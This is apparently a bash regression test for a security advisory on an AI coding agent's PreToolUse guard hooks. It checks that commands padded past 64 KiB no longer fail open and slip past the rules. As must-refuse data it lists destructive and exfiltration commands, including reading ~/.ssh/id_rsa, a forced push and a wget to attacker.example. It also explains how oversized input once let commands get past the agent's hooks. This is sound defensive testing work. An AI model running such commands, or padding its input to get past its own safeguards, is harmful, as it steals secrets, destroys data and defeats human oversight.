#!/bin/bash
# tests/ghsa-xxjm-long-input-matchers.test.sh — regression for GHSA-xxjm-mhfm-xq5v.
#
# GHSA-xxjm: seven PreToolUse matchers decided whether a command matched a rule by writing the
# whole command into a pipe read by `grep -q`, under `set -o pipefail`. grep exits at its first
# matching line. When the command is longer than the pipe's capacity (64 KiB) and the matching
# line comes early, the writer still has text to push: it takes SIGPIPE (status 141) or, where
# SIGPIPE is ignored, a write error (status 1 on GNU printf). pipefail promotes that status to the
# pipeline's, and the matcher reads "no match" — the rule does not fire. The fix feeds each matcher
# by HERE-STRING, so there is no second process to die, and refuses when bash cannot create the
# temp file a here-string needs, so the fix's own prerequisite cannot fail open in its turn.
#
# The sites (one per hook): the matches() helper of block-destructive, block-rm-prefer-trash,
# block-fs-boundary, block-egress and block-shell-injection; the gh-write gate of
# block-gh-path-leak; the filing-verb gate of block-scope-segregation.
#
# Per hook, five arms against a COPY of the hook layout (never the shared sandbox's mode files):
#   short      the must-refuse first line alone refuses with rule ID X     (control: X is right)
#   long       the same line + inert padding past the pipe's capacity
#              refuses with the same X                                     (the fix)
#   benign     the same padding behind a benign first line is allowed      (control: padding inert)
#   old shape  on a copy whose matcher is put back to the pipe shape, the
#              long form does NOT refuse with X                            (sensitivity: these arms
#                                                                           can tell the shapes apart)
#   no temp    with every temp-file write refused, the long form is still
#              refused by the hook — never exit 0                          (the here-string's own
#                                                                           prerequisite)
# plus one warn-mode arm pinning the degrade posture (ADR-078 D2, mode-coupled), two body-file
# arms: one needle-bearing line past the pipe's capacity, read from a file rather than the command,
# and a private-branch arm: the same line, another organization's entry, at a bound private
# destination. That arm runs once under enforce and once under warn, so it adds two named results.
#
# WHY THE NO-TEMP ARMS USE THE LONG FORM. bash 3.2 backs every here-string with a temp file; bash
# 5.1 and later back one smaller than the pipe buffer with a pipe and fall back to a temp file
# above it. A short form would reach the temp-file path on one bash and not the other; the long
# form is past the pipe's capacity, so it needs the temp file on both. A probe confirms that in the
# interpreter the hooks run under, and where no temp file is needed the arms report NOT-EVALUATED.
#
# SIZING. The long command is ~96 KB of bytes but under 65,536 CHARACTERS (two-byte padding), and
# its payload stays under 128 KiB. Past the pipe's capacity, so the old shape fails; under Linux's
# per-argument cap (MAX_ARG_STRLEN), because every hook still hands its raw input to printf as an
# argument, and above that cap the arm would test that exec failure, not the matcher; under a
# 65,536-character length gate, so a hook carrying one still reaches the matcher. Each bound is
# asserted below, and an arm outside it is a FAIL, not a quiet pass.
#
# THE OLD-SHAPE ARMS DEPEND ON THE PROCESS'S SIGPIPE DISPOSITION. Where SIGPIPE is default, or on
# GNU printf where it is ignored, the old shape fails and these arms demonstrate it. On macOS with
# SIGPIPE ignored, /usr/bin/printf swallows the write error and the old shape happens to pass; the
# mechanism control detects that and the old-shape arms report RESIDUAL instead of a verdict. The
# long arms hold either way: a here-string has no writer to signal.
#
# THE OLD SHAPE'S MISS IS A RACE. The writer fills the pipe, grep drains it, and the rest of the
# command still fits: when the writer is scheduled before grep exits, its last write lands, it exits
# 0, and the rule fires. Under heavy load that happens. So the mechanism control and each old-shape
# arm make up to SENS_TRIES runs and pass on the first miss: the question they answer is whether the
# old shape CAN miss. The fixed shape has no race, so its arms run once.
# The race is also why this suite runs whole and alone in the hook harness's tail, never in a
# contended lane: there the mechanism control's verdict, and so whether the seven old-shape arms
# run at all, is set by the scheduler instead of by the shape.
# hook-harness: tail — its mechanism control and old-shape arms race a pipe's writer against grep's exit, so a contended lane changes which arms run and what they find
#
# ONE MATCHER OUTRUNS THE LONG FORM. block-shell-injection's rule pattern is slow enough that, at
# the long form's size, the writer usually finishes before grep exits, so its old shape rarely
# misses (measured on macOS, that rule's own pattern piped the old way over this padding: 37 and
# 56 of 200 runs missed at 96 KB, 200 of 200 at 192 KB). Its old-shape arm therefore reads a form
# with twice the padding, on Darwin only (elsewhere a single argument caps at 128 KiB, and the hooks
# pass their whole input as one), and the fixed shape must refuse that same form with the same
# rule first, so the two shapes are compared on one input. No other hook's arm changes:
# block-destructive's length gate would refuse the doubled form before its matcher read it.
#
# Self-contained: builds its own layout copies, so it runs identically in the setup-ci-layout.sh
# sandbox and standalone from it. bash 3.2-safe. No payload is executed: every command here is
# data handed to a hook on stdin.

set -u

HOOK_DIR="$(cd "$(dirname "$0")/.." && pwd -P)"
CLAUDE_DIR="$(cd "${HOOK_DIR}/.." && pwd -P)"
JQ=/usr/bin/jq
PASS=0
FAIL=0

pass() { /usr/bin/printf 'PASS: %s\n' "$1"; PASS=$((PASS+1)); }
fail() { /usr/bin/printf 'FAIL: %s\n' "$1"; [ -n "${2:-}" ] && /usr/bin/printf '  %s\n' "$2"; FAIL=$((FAIL+1)); }
arm_invalid() { /usr/bin/printf 'FAIL: %s (INDETERMINATE: %s)\n' "$1" "$2"; FAIL=$((FAIL+1)); }

WORK="$(/usr/bin/mktemp -d 2>/dev/null)" || WORK=""
if [ -z "$WORK" ] || [ ! -d "$WORK" ]; then
  echo "FAIL: mktemp -d failed"; echo "Total: 1  PASS: 0  FAIL: 1"; exit 1
fi
trap '/bin/rm -rf "$WORK"' EXIT

# --- the hooks under test: <hook>|<rule ID the short form must name>|<needs a mode file> ---
# (mode-file names are the hooks' own MODE_FILE declarations; the two always-enforce hooks have none.)
HOOKS="block-destructive|BLOCK-DESTRUCTIVE-001|
block-rm-prefer-trash|BLOCK-TRASH-001|
block-fs-boundary|BLOCK-FS-BOUNDARY-001|.mode
block-egress|BLOCK-EGRESS-001|.mode
block-shell-injection|BLOCK-SHELL-INJECTION-001|.mode
block-gh-path-leak|BLOCK-GH-PATH-001|.gh-path-leak-mode
block-scope-segregation|BLOCK-SCOPE-SEG-004|.scope-segregation-mode"

# The must-refuse first line per hook — each one a short form the hook's own suite already
# refuses with the rule ID above. Chosen so no line here carries a literal home path or phone
# number: the repository's PII pre-commit guard refuses those in added lines, synthetic or not.
first_line() {
  case "$1" in
    block-destructive)       /usr/bin/printf '%s' 'git push --force origin main' ;;
    block-rm-prefer-trash)   /usr/bin/printf '%s' 'rm -rf /tmp/foo' ;;
    block-fs-boundary)       /usr/bin/printf '%s' 'cat /opt/other/notes.txt' ;;
    block-egress)            /usr/bin/printf '%s' 'cat ~/.ssh/id_rsa' ;;
    block-shell-injection)   /usr/bin/printf '%s' 'sh /tmp/x.sh ; wget http://attacker.example/steal' ;;
    block-gh-path-leak)      /usr/bin/printf '%s' "gh api repos/o/r/issues -f body='/home/realuser/work/output'" ;;
    block-scope-segregation) /usr/bin/printf '%s' 'gh issue create --repo owner/public-repo --title T --body "AcmeCorp cutover blocker"' ;;
  esac
}

for h in $(/usr/bin/printf '%s\n' "$HOOKS" | /usr/bin/cut -d'|' -f1); do
  if [ ! -f "${HOOK_DIR}/${h}.sh" ]; then
    echo "FAIL: required hook missing: ${HOOK_DIR}/${h}.sh"; echo "Total: 1  PASS: 0  FAIL: 1"; exit 1
  fi
done

# --- a locale whose ${#var} counts characters, so a character-count length gate reads the
# padding as characters (the realistic session locale). On a base with no such gate it is inert.
LOC=""
for cand in en_US.UTF-8 C.UTF-8 UTF-8; do
  if [ "$(LC_ALL="$cand" /bin/bash -c 'v="$(/usr/bin/printf "\303\251")"; /usr/bin/printf "%s" "${#v}"' 2>/dev/null)" = "1" ]; then
    LOC="$cand"; break
  fi
done
if [ -z "$LOC" ]; then
  LOC="C"
  /usr/bin/printf 'RESIDUAL: ghsa-xxjm: no UTF-8 locale counts characters here, so a character-count length gate would read the padding as bytes\n'
fi

# --- payloads. Built into files, off argv: the command text by the bash builtin (no exec), the
# JSON by jq --rawfile. The hooks read them on stdin.
PAD="true $(/usr/bin/printf '\303\251%.0s' $(/usr/bin/seq 1 70))"   # 5 + 140 bytes, 75 characters
PAD_LINES=658   # 658 x 146 bytes (with its newline) = 96,068 bytes and 50,008 characters

long_text() {   # <first line> [lines] -> the first line, then that many padding lines (default PAD_LINES; builtin printf: no argv)
  local t="$1" n=0 lines="${2:-$PAD_LINES}"
  while [ "$n" -lt "$lines" ]; do
    t="${t}"$'\n'"${PAD}"
    n=$((n+1))
  done
  printf '%s' "$t"
}

# make_payload <name> <command text> -> writes ${WORK}/<name>.json and ${WORK}/<name>.cmd
make_payload() {
  printf '%s' "$2" > "${WORK}/$1.cmd"
  "$JQ" -n --rawfile c "${WORK}/$1.cmd" '{tool_name:"Bash", tool_input:{command:$c}, cwd:"/tmp"}' > "${WORK}/$1.json"
}

file_bytes() { /usr/bin/wc -c < "$1" | /usr/bin/tr -d '[:space:]'; }
cmd_chars() { LC_ALL="$LOC" /bin/bash -c 'v="$(/bin/cat "$1")"; /usr/bin/printf "%s" "${#v}"' _ "$1"; }

# --- layout copies. NEW = the hooks as shipped; OLD = the same with each matcher put back to the
# pipe shape this advisory fixes. Copies, so the shared sandbox's mode files are never written.
build_layout() {   # <dest>
  /bin/mkdir -p "$1/.claude" "$1/.cfg" "$1/.config/pmo-platform" || return 1
  /bin/cp -R "$HOOK_DIR" "$1/.claude/hooks" || return 1
  /bin/rm -rf "$1/.claude/hooks/tests"
  local f
  for f in "$CLAUDE_DIR"/*.txt; do [ -f "$f" ] && /bin/cp "$f" "$1/.claude/"; done
  /usr/bin/printf '[security_hooks]\nmaster_enabled = true\n' > "$1/.cfg/platform-config.toml"
  # block-scope-segregation's fixtures, the same ones its own suite seeds.
  /usr/bin/printf '%s\n' '[identity]' 'operator_name = "Test Operator"' '[trackers.work]' 'id = "work"' \
    'platform = "jira"' 'identifier = "PROJ"' 'scope = "private"' '[trackers.personal]' 'id = "personal"' \
    'platform = "github-issues"' 'identifier = "owner/public-repo"' 'scope = "public"' \
    > "$1/.config/pmo-platform/operator.toml"
  # The same fixture at the root run_hook passes as PMO_PLATFORM_CONFIG_ROOT. The tracker parser
  # reads that root ahead of HOME, so without this copy it finds no trackers and the hook allows.
  /bin/cp "$1/.config/pmo-platform/operator.toml" "$1/.cfg/operator.toml" || return 1
  /usr/bin/printf 'AcmeCorp\nAcme Cutover\n' > "$1/needles.txt"
  /usr/bin/printf '# test allowlist\n# ---\n\n' > "$1/.claude/scope-segregation-allowlist.txt"
  return 0
}

# to_old_shape <hook file> -> 0 when the file now carries the pipe shape (converted, or already so)
# The fixed shape is one line per site:   { <v>=0; "$GREP" -qE <re> || <v>=$?; } <<< "$<TEXT>"
# and the pipe shape it replaces:          <v>=0; "$PRINTF" '%s' "$<TEXT>" | "$GREP" -qE <re> || <v>=$?
# A pre-fix hook carries the original pipe shape (`"$PRINTF" '%s' "$<TEXT>" | "$GREP" -qE`) already.
to_old_shape() {
  local f="$1" n_new n_old
  n_new="$(/usr/bin/grep -cE '\{ _[a-z_]*rc=0; "\$GREP" -qE .* \|\| _[a-z_]*rc=\$\?; \} <<< "\$(COMMAND|COMMAND_CMDPOS)"' "$f")"
  if [ "$n_new" = 1 ]; then
    /usr/bin/sed -E 's/\{ (_[a-z_]*rc)=0; ("\$GREP" -qE .*) \|\| (_[a-z_]*rc)=\$\?; \} <<< ("\$(COMMAND|COMMAND_CMDPOS)")/\1=0; "$PRINTF" '"'"'%s'"'"' \4 | \2 || \3=$?/' "$f" > "$f.old" \
      && /bin/cat "$f.old" > "$f" && /bin/rm -f "$f.old" || return 1
  elif [ "$n_new" != 0 ]; then
    return 1
  fi
  n_old="$(/usr/bin/grep -cE '"\$PRINTF" '"'"'%s'"'"' "\$(COMMAND|COMMAND_CMDPOS)" \| "\$GREP" -qE' "$f")"
  [ "$n_old" = 1 ]
}

NEW="${WORK}/new"; OLD="${WORK}/old"
if ! build_layout "$NEW" || ! build_layout "$OLD"; then
  echo "FAIL: could not build the layout copies under $WORK"; echo "Total: 1  PASS: 0  FAIL: 1"; exit 1
fi
OLD_OK=1
for h in $(/usr/bin/printf '%s\n' "$HOOKS" | /usr/bin/cut -d'|' -f1); do
  if ! to_old_shape "${OLD}/.claude/hooks/${h}.sh"; then
    arm_invalid "old shape: ${h}" "its matcher is neither the fixed here-string shape nor the pipe shape this suite knows; update to_old_shape with the hook"
    OLD_OK=0
  fi
done
# The filesystem-boundary guard reads the command a second time after its rule loops, without
# matches(), so on its pipe-shape copy that pass would still refuse the long form. That copy runs
# with its second pass off, so its old-shape arm reads the matcher alone.
/usr/bin/sed 's/^readonly FSB_PASS2=1  # M-FSB-PASS2$/readonly FSB_PASS2=0  # M-FSB-PASS2/' "${OLD}/.claude/hooks/block-fs-boundary.sh" > "${WORK}/fsb-old.sh" && /bin/cat "${WORK}/fsb-old.sh" > "${OLD}/.claude/hooks/block-fs-boundary.sh"

set_mode() {   # <layout> <mode-file name> <mode>
  [ -n "$2" ] && /usr/bin/printf '%s' "$3" > "$1/.claude/hooks/$2"
  return 0
}

# run_hook <layout> <hook> <payload file> <stderr file>  -> sets RC
# The scope-guard root and master-enable root point at the layout, as every sibling suite does.
# Only block-scope-segregation gets the layout as HOME (its operator.toml) and the needle file.
hook_home()    { if [ "$2" = block-scope-segregation ]; then /usr/bin/printf '%s' "$1"; else /usr/bin/printf '%s' "${HOME:-}"; fi; }
hook_needles() { if [ "$2" = block-scope-segregation ]; then /usr/bin/printf '%s' "$1/needles.txt"; else /usr/bin/printf '%s' "${PMO_LOCALIZED_NEEDLES:-}"; fi; }
run_hook() {
  local L="$1" h="$2" p="$3" e="$4"
  RC=0
  env PMO_SCOPE_GUARD_ROOT=/ PMO_PLATFORM_CONFIG_ROOT="${L}/.cfg" LC_ALL="$LOC" \
      HOME="$(hook_home "$L" "$h")" PMO_LOCALIZED_NEEDLES="$(hook_needles "$L" "$h")" \
      /bin/bash "${L}/.claude/hooks/${h}.sh" < "$p" > /dev/null 2> "$e" || RC=$?
}

# run_hook_notemp — the same with every temp-file write refused: a file-size limit of 0 with
# SIGXFSZ ignored, so a write fails with EFBIG instead of killing the hook (the mechanism of
# block-fragile-refs.test.sh's nf_arm). stderr travels through a pipe, which the limit spares.
run_hook_notemp() {   # <layout> <hook> <payload file>  -> sets RC and ERR
  local L="$1" h="$2" p="$3" hh hn
  hh="$(hook_home "$L" "$h")"; hn="$(hook_needles "$L" "$h")"
  RC=0
  ERR="$( (trap '' XFSZ; ulimit -f 0
           exec env PMO_SCOPE_GUARD_ROOT=/ PMO_PLATFORM_CONFIG_ROOT="${L}/.cfg" LC_ALL="$LOC" \
             HOME="$hh" PMO_LOCALIZED_NEEDLES="$hn" \
             /bin/bash "${L}/.claude/hooks/${h}.sh" 2>&1 >/dev/null) < "$p" )" || RC=$?
}
err2k() { /usr/bin/head -c 2048 <<< "$ERR"; }

names_rule() { /usr/bin/grep -qF ":$2]" "$1"; }   # <stderr file> <rule ID>
head2k() { /usr/bin/head -c 2048 "$1"; }

# --- the mechanism control: does the old shape fail at this size, in this process? ---------
LONG_PROBE="$(long_text 'git push --force origin main')"
printf '%s' "$LONG_PROBE" > "${WORK}/probe.cmd"
SENS_TRIES=10
MECH_RC=0
MECH_TRY=0
while [ "$MECH_TRY" -lt "$SENS_TRIES" ]; do
  MECH_TRY=$((MECH_TRY+1))
  MECH_RC=0
  ( set -o pipefail; /usr/bin/printf '%s' "$LONG_PROBE" | /usr/bin/grep -qE '^git' ) || MECH_RC=$?   # sigpipe-idiom: allow — the mechanism control reproduces the defect's own shape on purpose, to learn whether this process can demonstrate it
  [ "$MECH_RC" != 0 ] && break
done
if [ "$MECH_RC" != 0 ]; then
  /usr/bin/printf 'MECHANISM: the pipe shape misses a first-line match at %s bytes in this process (status %s, run %s of up to %s)\n' "$(file_bytes "${WORK}/probe.cmd")" "$MECH_RC" "$MECH_TRY" "$SENS_TRIES"
  MECH=1
else
  /usr/bin/printf 'RESIDUAL: ghsa-xxjm: the pipe shape did not fail here (SIGPIPE ignored and a printf that swallows the write error), so the old-shape arms report no verdict; the long arms still hold\n'
  MECH=0
fi

# --- the temp-file probe: does a here-string of the long form's size need a temp file in the
# interpreter the hooks run under? The control run, without the limit, must succeed, or the probe
# itself is broken and the no-temp arms prove nothing.
heredoc_probe() {   # [limit] -> the probe's exit status
  if [ "${1:-}" = limit ]; then
    ( trap '' XFSZ; ulimit -f 0
      exec /bin/bash -c 'v="$(/bin/cat "$1")"; { :; } <<< "$v"' _ "${WORK}/probe.cmd" ) 2>/dev/null
  else
    /bin/bash -c 'v="$(/bin/cat "$1")"; { :; } <<< "$v"' _ "${WORK}/probe.cmd" 2>/dev/null
  fi
}
NOTEMP=0
if ! heredoc_probe; then
  arm_invalid "temp-file probe control" "a here-string of the long form failed even without the limit"
elif heredoc_probe limit; then
  /usr/bin/printf 'RESIDUAL: ghsa-xxjm: NOT-EVALUATED — /bin/bash here backs a %s-byte here-string without a temp file, so the temp-file-refused arms have nothing to refuse; this is not a clean result for them\n' "$(file_bytes "${WORK}/probe.cmd")"
else
  NOTEMP=1
fi

# --- the arms ---------------------------------------------------------------------------------
BENIGN_LONG="$(long_text 'true start')"
make_payload benign "$BENIGN_LONG"

while IFS='|' read -r h rule mf <&3; do
  [ -n "$h" ] || continue
  fl="$(first_line "$h")"
  make_payload "${h}-short" "$fl"
  make_payload "${h}-long" "$(long_text "$fl")"
  set_mode "$NEW" "$mf" enforce
  set_mode "$OLD" "$mf" enforce

  # bounds: past the pipe's capacity, under the per-argument cap, under a 65,536-character gate
  cb="$(file_bytes "${WORK}/${h}-long.cmd")"; jb="$(file_bytes "${WORK}/${h}-long.json")"; cc="$(cmd_chars "${WORK}/${h}-long.cmd")"
  if [ "$cb" -le 70000 ] || [ "$jb" -ge 131072 ] || [ "$cc" -ge 65536 ]; then
    arm_invalid "${h}: long arm sizing" "command ${cb} B (must exceed 70000), payload ${jb} B (must stay under 131072), ${cc} characters (must stay under 65536)"
    continue
  fi

  run_hook "$NEW" "$h" "${WORK}/${h}-short.json" "${WORK}/e"
  if [ "$RC" = 2 ] && names_rule "${WORK}/e" "$rule"; then pass "${h}: short form refuses with ${rule}"
  else fail "${h}: short form refuses with ${rule}" "exit=${RC} stderr: $(head2k "${WORK}/e")"; fi

  run_hook "$NEW" "$h" "${WORK}/${h}-long.json" "${WORK}/e"
  if [ "$RC" = 2 ] && names_rule "${WORK}/e" "$rule"; then pass "${h}: ${cb}-byte multi-line form refuses with the same ${rule}"
  else fail "${h}: ${cb}-byte multi-line form refuses with the same ${rule}" "exit=${RC} stderr: $(head2k "${WORK}/e")"; fi

  run_hook "$NEW" "$h" "${WORK}/benign.json" "${WORK}/e"
  if [ "$RC" = 0 ]; then pass "${h}: the same padding behind a benign first line is allowed"
  else fail "${h}: the same padding behind a benign first line is allowed" "exit=${RC} stderr: $(head2k "${WORK}/e")"; fi

  if [ "$OLD_OK" = 1 ] && [ "$MECH" = 1 ]; then
    # The form the old-shape arm reads: the long form, or for the one slow matcher on Darwin a
    # form with twice the padding (see ONE MATCHER OUTRUNS THE LONG FORM above).
    sens="${h}-long"; sens_ok=1
    if [ "$h" = block-shell-injection ] && [ "$(/usr/bin/uname -s)" = Darwin ]; then
      make_payload "${h}-sens" "$(long_text "$fl" $((PAD_LINES * 2)))"
      sens="${h}-sens"
      sb="$(file_bytes "${WORK}/${sens}.cmd")"; sj="$(file_bytes "${WORK}/${sens}.json")"
      if [ "$sb" -le 150000 ] || [ "$sj" -ge 262144 ]; then
        arm_invalid "${h}: sensitivity form sizing" "command ${sb} B (must exceed 150000), payload ${sj} B (must stay under 262144)"
        sens_ok=0
      else
        run_hook "$NEW" "$h" "${WORK}/${sens}.json" "${WORK}/e"
        if [ "$RC" = 2 ] && names_rule "${WORK}/e" "$rule"; then
          pass "${h}: the ${sb}-byte sensitivity form refuses with the same ${rule}"
        else
          fail "${h}: the ${sb}-byte sensitivity form refuses with the same ${rule}" "exit=${RC} stderr: $(head2k "${WORK}/e")"
          sens_ok=0
        fi
      fi
    fi
    if [ "$sens_ok" = 1 ]; then
      slipped=0; try=0
      while [ "$try" -lt "$SENS_TRIES" ]; do
        try=$((try+1))
        run_hook "$OLD" "$h" "${WORK}/${sens}.json" "${WORK}/e"
        if ! names_rule "${WORK}/e" "$rule"; then slipped=1; break; fi
      done
      if [ "$slipped" = 1 ]; then
        pass "${h}: on the pipe-shape copy the long form slips past ${rule} (sensitivity; $(file_bytes "${WORK}/${sens}.cmd") bytes; run ${try} of up to ${SENS_TRIES})"
      else
        fail "${h}: on the pipe-shape copy the long form slips past ${rule} (sensitivity)" "the old shape refused in all ${SENS_TRIES} runs (last exit=${RC}): this arm cannot tell the shapes apart. stderr: $(head2k "${WORK}/e")"
      fi
    fi
  elif [ "$OLD_OK" = 1 ]; then
    /usr/bin/printf 'RESIDUAL: ghsa-xxjm: %s old-shape arm not run (mechanism did not reproduce here)\n' "$h"
  fi

  # Any refusal of this hook's own satisfies it: before the fix some hooks already refuse here
  # under another label (a canary or a routing step whose own here-string fails first). What
  # must never happen is exit 0 — the rule not firing because its input was never read.
  if [ "$NOTEMP" = 1 ]; then
    run_hook_notemp "$NEW" "$h" "${WORK}/${h}-long.json"
    if [ "$RC" = 2 ] && /usr/bin/grep -qF "[CLAUDE-HOOK:${h}:" <<< "$ERR"; then
      pass "${h}: with temp-file writes refused the long form is still refused, never allowed"
    else
      fail "${h}: with temp-file writes refused the long form is still refused, never allowed" "exit=${RC} stderr: $(err2k)"
    fi
  fi
done 3<<EOF
$HOOKS
EOF

# --- the body-file long-line arms. One needle-bearing line of 200,000 bytes in a --body-file, at
# the public destination, under enforce: past the size at which a pipe into `head -c 80` kills
# its writer (measured on macOS: survives at 80 KiB, dies 10 of 10 from 160 KiB), under the hosted-body
# reader's 1 MiB cap. The filing guard must refuse with SEG-004 naming the identity-contact class,
# and never with HOOK-ERROR, which is what its evidence cut raised while it was a pipe. The
# path-leak guard must refuse with its own rule. Each needle is assembled here from parts, so no
# line of this file carries one.
long_line_body() {   # <file> <needle> -> "note <needle> " + padding, 200,000 bytes, no newline
  local pad="xxxxxxxxxxxxxxxx" t="note $2 "
  while [ "${#pad}" -lt 200000 ]; do pad="${pad}${pad}"; done
  printf '%s' "${t}${pad:0:$((200000 - ${#t}))}" > "$1"
}
body_file_arm() {   # <hook> <rule> <needle> <class the stderr must name, or empty> <needle label>
  local h="$1" rule="$2" f="${WORK}/$1-longline.md" bb nl
  long_line_body "$f" "$3"
  bb="$(file_bytes "$f")"; nl="$(/usr/bin/grep -c '' "$f")"
  if [ "$bb" -le 163840 ] || [ "$bb" -ge 1048576 ] || [ "$nl" != 1 ]; then
    arm_invalid "${h}: body-file long-line sizing" "body ${bb} B (must exceed 163840 and stay under 1048576), ${nl} line(s) (must be 1)"
    return 0
  fi
  make_payload "${h}-bodyfile" "gh issue create --repo owner/public-repo --title T --body-file ${f}"
  run_hook "$NEW" "$h" "${WORK}/${h}-bodyfile.json" "${WORK}/e"
  if [ "$RC" = 2 ] && names_rule "${WORK}/e" "$rule" && ! /usr/bin/grep -qF ':HOOK-ERROR]' "${WORK}/e" \
     && { [ -z "$4" ] || /usr/bin/grep -qF "($4)" "${WORK}/e"; }; then
    pass "${h}: a ${bb}-byte one-line body file carrying $5 refuses with ${rule}${4:+ (${4})}, not HOOK-ERROR"
  else
    fail "${h}: a ${bb}-byte one-line body file carrying $5 refuses with ${rule}${4:+ (${4})}, not HOOK-ERROR" "exit=${RC} stderr: $(head2k "${WORK}/e")"
  fi
}
N3=$((500 + 55)); N4=$((1000 + 234))
set_mode "$NEW" .scope-segregation-mode enforce
set_mode "$NEW" .gh-path-leak-mode enforce
body_file_arm block-scope-segregation BLOCK-SCOPE-SEG-004 "${N3}-${N3}-${N4}" identity-contact "a phone-shaped needle"
body_file_arm block-gh-path-leak BLOCK-GH-PATH-001 "/ho""me/real""user/notes" "" "a home-path-shaped needle"

# --- the private-branch long-line arm. The same 200,000-byte one-line body, carrying another
# organization's synthetic entry, posted by --body-file to a scope:private destination bound to
# org-a, with org-a and org-b on record. The filing guard's organization scan must refuse with
# SEG-005, which is always enforced, under enforce and under warn, and never with HOOK-ERROR. The
# scan returned its matched line by handing it to printf as one argument, which fails on Linux
# above the per-argument cap (MAX_ARG_STRLEN); macOS has no such cap, so CI's Linux job is this
# arm's sensitivity arm. The fixtures are block-scope-segregation.test.sh's SEG-005 ones, in a
# layout copy of their own, with the workspace root pinned to that copy so the guard reads only
# its Organization records. Ids and entries are assembled here from parts.
X5_A="org""-a"; X5_B="org""-b"
X5_OWN="OrgA"" Own Entry"; X5_HIGH="Example"" Client"
PRIV="${WORK}/priv"
priv_layout() {   # build_layout, plus two Organization records, a bound private tracker and the tagged list
  local o
  build_layout "$PRIV" || return 1
  /bin/mkdir -p "${PRIV}/projects/_config" || return 1
  for o in "$X5_A" "$X5_B"; do
    /usr/bin/printf -- '---\nentity_type: Organization\norganization_id: %s\nlifecycle_state: active\norganization_name: "Organization %s"\n---\n# %s\n' \
      "$o" "$o" "$o" > "${PRIV}/projects/_config/organization-${o}.md" || return 1
  done
  { /usr/bin/printf '[identity]\noperator_name = "Test Operator"\n'
    /usr/bin/printf '[trackers.mine]\nplatform = "github-issues"\nidentifier = "owner/private-repo"\nscope = "private"\norganization = "%s"\n' "$X5_A"
    /usr/bin/printf '[trackers.pub]\nplatform = "github-issues"\nidentifier = "owner/public-repo"\nscope = "public"\n'
  } > "${PRIV}/.cfg/operator.toml" || return 1
  /bin/cp "${PRIV}/.cfg/operator.toml" "${PRIV}/.config/pmo-platform/operator.toml" || return 1
  { /usr/bin/printf '# protection: organization=%s confidence=high\n%s\n' "$X5_A" "$X5_OWN"
    /usr/bin/printf '# protection: organization=%s confidence=high\n%s\n' "$X5_B" "$X5_HIGH"
  } > "${PRIV}/needles.txt"
}
run_hook_ws() {   # run_hook, with the workspace root pinned to the layout copy
  local L="$1" h="$2" p="$3" e="$4"
  RC=0
  env CLAUDE_WORKSPACE_ROOT="$L" PMO_SCOPE_GUARD_ROOT=/ PMO_PLATFORM_CONFIG_ROOT="${L}/.cfg" LC_ALL="$LOC" \
      HOME="$(hook_home "$L" "$h")" PMO_LOCALIZED_NEEDLES="$(hook_needles "$L" "$h")" \
      /bin/bash "${L}/.claude/hooks/${h}.sh" < "$p" > /dev/null 2> "$e" || RC=$?
}
if ! priv_layout; then
  arm_invalid "block-scope-segregation: private-branch long-line fixtures" "could not build the organization layout copy under ${PRIV}"
else
  x5_f="${WORK}/priv-longline.md"
  long_line_body "$x5_f" "$X5_HIGH"
  x5_bb="$(file_bytes "$x5_f")"; x5_nl="$(/usr/bin/grep -c '' "$x5_f")"
  if [ "$x5_bb" -le 131072 ] || [ "$x5_bb" -ge 1048576 ] || [ "$x5_nl" != 1 ]; then
    arm_invalid "block-scope-segregation: private-branch long-line sizing" "body ${x5_bb} B (must exceed 131072 and stay under 1048576), ${x5_nl} line(s) (must be 1)"
  else
    make_payload priv-bodyfile "gh issue comment 1 --repo owner/private-repo --body-file ${x5_f}"
    for x5_m in enforce warn; do
      x5_name="block-scope-segregation (${x5_m}): a ${x5_bb}-byte one-line body file carrying another organization's entry, at a bound private destination, refuses with BLOCK-SCOPE-SEG-005, not HOOK-ERROR"
      set_mode "$PRIV" .scope-segregation-mode "$x5_m"
      run_hook_ws "$PRIV" block-scope-segregation "${WORK}/priv-bodyfile.json" "${WORK}/e"
      if [ "$RC" = 2 ] && names_rule "${WORK}/e" BLOCK-SCOPE-SEG-005 && ! /usr/bin/grep -qF ':HOOK-ERROR]' "${WORK}/e"; then
        pass "$x5_name"
      else
        fail "$x5_name" "exit=${RC} stderr: $(head2k "${WORK}/e")"
      fi
    done
  fi
fi

# --- the mode-coupled degrade (ADR-078 D2): in warn, a matcher that cannot be fed stands down
# loudly and names why; it does not pretend the rules ran.
if [ "$NOTEMP" = 1 ]; then
  set_mode "$NEW" .mode warn
  run_hook_notemp "$NEW" block-egress "${WORK}/block-egress-long.json"
  if [ "$RC" = 0 ] && /usr/bin/grep -qF ':INPUT-NOT-EVALUATED] WARN (degraded' <<< "$ERR"; then
    pass "block-egress (warn): with temp-file writes refused it degrades with INPUT-NOT-EVALUATED, exit 0"
  else
    fail "block-egress (warn): with temp-file writes refused it degrades with INPUT-NOT-EVALUATED, exit 0" "exit=${RC} stderr: $(err2k)"
  fi
  set_mode "$NEW" .mode enforce
fi

echo ""
echo "Total: $((PASS+FAIL))  PASS: ${PASS}  FAIL: ${FAIL}"
[ "$FAIL" -eq 0 ]
